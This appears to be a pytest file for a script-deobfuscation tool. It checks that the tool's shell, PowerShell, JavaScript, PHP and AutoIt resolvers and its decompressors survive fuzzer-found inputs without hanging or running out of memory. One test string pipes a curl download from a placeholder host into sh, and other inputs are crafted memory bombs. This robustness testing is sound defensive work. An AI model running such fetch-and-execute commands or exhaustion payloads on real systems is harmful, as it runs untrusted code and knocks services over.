"""Files the fuzzer (scripts/fuzz.py) found, reduced: none may hang, fill the memory or take the module down."""

from __future__ import annotations

import bz2
import gzip
import lzma
import subprocess
import sys
import zlib
from pathlib import Path

import pytest

from docutracex import inflate

ROOT = Path(__file__).resolve().parent.parent


@pytest.mark.parametrize("code", [
    "from docutracex.resolve import sh_eval; sh_eval.resolve('echo \"a $/ b\"\\n')",
    "from docutracex.resolve import sh_eval; sh_eval.resolve('echo ' + '$(' * 3000 + '\\nx' * 100)",
    "from docutracex.resolve import ps_eval; ps_eval.resolve('function f { param($a')",
    "from docutracex.resolve import ps_eval; ps_eval.resolve('If ($a) { start-job { param(')",
    "from docutracex.resolve import py_eval; py_eval.resolve('x = ' + '(' * 5000)",
    "from docutracex.resolve import au3_eval; au3_eval.resolve('$a = ' + '9' * 9000 + '\\n')",
    "from docutracex.resolve import au3_eval; au3_eval.resolve('For $i = 1 5\\n$a=1\\nNext\\n')",
])
def test_these_end(code: str) -> None:
    subprocess.run([sys.executable, "-c", code], cwd=ROOT, check=True, timeout=60, capture_output=True)


@pytest.mark.skipif(sys.platform == "win32", reason="the limit of this test is RLIMIT_AS")
@pytest.mark.parametrize(("module", "code"), [
    ("sh_eval", "X=ab\n" + "X=$X$X\n" * 60), ("ps_eval", '$a="ab"\n' + '$a="$a$a"\n' * 60),
    ("ps_eval", '$a="ab".PadLeft(2147483647)\n'), ("ps_eval", "$a=1,2\n" + "$a=$a+$a\n" * 60),
    ("js_eval", "var a=[1,2];" + "a=a.concat(a);" * 60), ("js_eval", 'var a="a".padStart(4e9)'),
    ("PHP", "<?php $a=[1];" + "$a=array_merge($a,$a);" * 60 + "eval($a);"),
])
def test_what_doubles_has_a_ceiling(module: str, code: str) -> None:
    run = ("import resource, sys; resource.setrlimit(resource.RLIMIT_AS, (2 << 30, 2 << 30))\n"
           + (f"from docutracex.resolve import dyn_eval; dyn_eval.resolver({module!r})({code!r}, 't')" if module[0].isupper()
              else f"from docutracex.resolve import {module}; {module}.resolve({code!r})"))
    subprocess.run([sys.executable, "-c", run], cwd=ROOT, check=True, timeout=90, capture_output=True)


def test_a_lone_dollar_is_text() -> None:
    from docutracex.resolve import sh_eval
    s = sh_eval.resolve('A="cost $/ x"\ncurl "http://files.example/$A.sh" | sh\n')
    assert "cost $/ x" in str(vars(s)) + str([vars(x) for x in s.stages if hasattr(x, "__dict__")])


def test_bounded_decompression_is_the_same_as_the_library() -> None:
    p = b"invoice " * 4000
    raw = zlib.compressobj(9, zlib.DEFLATED, -15)
    assert inflate.unzlib(zlib.compress(p)) == p and inflate.unzlib(raw.compress(p) + raw.flush(), -15) == p
    for mod, f in ((gzip, inflate.ungzip), (bz2, inflate.unbz2), (lzma, inflate.unlzma)):
        z = mod.compress(p)
        assert f(z) == p and f(z * 3) == p * 3 == mod.decompress(z * 3)
        with pytest.raises((ValueError, zlib.error)):
            f(z, 1000)
        with pytest.raises((zlib.error, EOFError)):
            f(z[:-9])
    assert inflate.unbz2(bz2.compress(p) + b"rest") == p
    for f in (inflate.unzlib, inflate.ungzip, inflate.unbz2, inflate.unlzma):
        with pytest.raises((zlib.error, OSError, lzma.LZMAError)):
            f(b"not compressed")
    with pytest.raises(zlib.error):
        inflate.unzlib(zlib.compress(p)[:-6])


def test_a_header_cannot_ask_for_all_the_memory() -> None:
    from docutracex.resolve import transforms as T
    box = bytes([0x5D]) + (0xFFFFFFFF).to_bytes(4, "little") + b"\xff" * 8 + b"\0" * 40      # a 4 GB dictionary
    with pytest.raises(lzma.LZMAError):
        inflate.unlzma(box)
    with pytest.raises(T.TransformError):
        T.unlzma(box)


def test_brotli_is_bounded(monkeypatch: pytest.MonkeyPatch) -> None:
    brotli = pytest.importorskip("brotli")
    from docutracex.resolve import transforms as T
    p = b"invoice " * 40000
    assert T.brotli_decompress(brotli.compress(p)) == p
    for bad in (b"no", brotli.compress(p)[:-3]):
        with pytest.raises(T.TransformError):
            T.brotli_decompress(bad)
    monkeypatch.setattr(T, "MAX_OUT", 1000)
    with pytest.raises(T.TransformError):
        T.brotli_decompress(brotli.compress(p))


def test_the_fuzzer_finds_and_saves(tmp_path: Path) -> None:
    sys.path.insert(0, str(ROOT / "scripts"))
    try:
        import fuzz
    finally:
        sys.path.pop(0)
    r = fuzz.run("sh_eval", 4, None, 7, tmp_path / "found")
    assert r["files"] > 3 and not r["found"]
